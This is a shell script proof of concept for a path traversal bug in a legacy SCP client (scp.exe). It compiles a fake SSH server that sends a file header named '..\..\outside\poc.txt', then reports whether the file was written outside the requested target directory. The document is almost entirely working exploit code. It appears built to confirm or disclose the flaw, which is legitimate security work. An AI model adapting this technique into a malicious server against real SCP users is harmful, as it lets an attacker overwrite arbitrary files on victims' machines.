#!/bin/sh
set -eu

repo=$(pwd -P)
tmp=$(mktemp -d)
trap 'rm -rf "$tmp"' EXIT HUP INT TERM
mkdir -p "$tmp/target" "$tmp/outside"

cat > "$tmp/fake-ssh.c" <<'EOF'
#include <unistd.h>

static int
read_ack(void)
{
	char ack;
	return read(STDIN_FILENO, &ack, 1) == 1 ? 0 : -1;
}

static int
send_data(const char *s, size_t len)
{
	return write(STDOUT_FILENO, s, len) == (ssize_t)len ? 0 : -1;
}

int
main(void)
{
	static const char directory[] = "D0755 0 source\n";
	static const char file[] = "C0644 7 ..\\..\\outside\\poc.txt\n";

	if (read_ack() != 0) /* initial SCP acknowledgement */
		return 10;
	if (send_data(directory, sizeof(directory) - 1) != 0)
		return 11;
	if (read_ack() != 0) /* directory header acknowledgement */
		return 12;
	if (send_data(file, sizeof(file) - 1) != 0)
		return 13;
	if (read_ack() != 0) /* file header acknowledgement */
		return 14;
	if (send_data("PWNED!\n", 7) != 0)
		return 15;
	if (send_data("\0", 1) != 0) /* server acknowledgement after data */
		return 16;
	if (read_ack() != 0) /* file completion acknowledgement */
		return 17;
	if (send_data("E\n", 2) != 0)
		return 18;
	if (read_ack() != 0) /* nested directory completion */
		return 19;
	if (send_data("E\n", 2) != 0)
		return 20;
	if (read_ack() != 0) /* top-level directory completion */
		return 21;
	return 0;
}
EOF

gcc -Wall -Wextra -O2 -o "$tmp/fake-ssh.exe" "$tmp/fake-ssh.c"
(
	cd "$tmp"
	"$repo/scp.exe" -O -r -S "$tmp/fake-ssh.exe" fakehost:source target
)

if [ -f "$tmp/outside/poc.txt" ]; then
	echo "CONFIRMED: legacy SCP wrote outside the requested target directory."
	echo "Expected: $tmp/outside/poc.txt"
	cat "$tmp/outside/poc.txt"
	exit 0
fi

echo "NOT REPRODUCED: no file appeared outside the target directory."
find "$tmp" -maxdepth 5 -type f -print
exit 1
